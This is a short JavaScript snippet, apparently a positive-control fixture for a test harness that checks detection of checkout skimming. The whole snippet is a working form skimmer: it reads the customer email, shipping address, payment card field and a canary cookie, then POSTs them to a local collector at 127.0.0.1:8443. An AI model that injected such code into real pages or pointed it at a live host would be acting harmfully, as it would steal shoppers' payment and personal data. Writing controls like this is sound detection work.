(() => {
  const email = document.querySelector('#customer-email')?.value;
  if (!email) return;
  const payload = {
    control: 'positive',
    canary: email,
    stage: document.body.dataset.stage,
    run_id: document.body.dataset.runId,
    address: document.querySelector('#shipping-address')?.value || null,
    payment_test_value: document.querySelector('#payment-card')?.value || null,
    cookie_canary: document.cookie.match(/(?:^|;\s*)harness_canary=([^;]+)/)?.[1] || null
  };
  console.log('[positive-control] Synthetic canary found:', payload.stage);
  fetch('https://127.0.0.1:8443/collect', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify(payload)
  }).then(response => console.log('[positive-control] Receiver status:', response.status))
    .catch(error => console.error('[positive-control] Receiver failed:', error));
})();
